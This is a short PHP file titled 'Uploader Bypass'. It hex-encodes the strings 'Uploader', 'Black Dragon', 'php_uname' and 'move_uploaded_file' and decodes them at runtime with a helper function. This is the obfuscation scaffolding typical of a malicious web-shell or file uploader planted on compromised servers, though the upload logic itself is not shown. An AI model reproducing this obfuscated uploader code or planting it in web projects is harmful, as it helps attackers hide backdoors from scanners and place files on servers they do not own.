<?php

    /**
        * Uploader Bypass
    **/

$main = [
    "55706C6F61646572",
    "426C61636B20447261676F6E",
    "7068705F756E616D65",
    "6D6F76655F75706C6F616465645F66696C65"
];

for ($i = 0; $i < count($main); $i++) {
    $bd[$i] = uh($main[$i]);
}

function uh($hex){
    $string='';
    for ($i=0; $i < strlen($hex)-1; $i+=2){
        $string .= chr(hexdec($hex[$i].$hex[$i+1]));
    }
    return $string;
}
?>
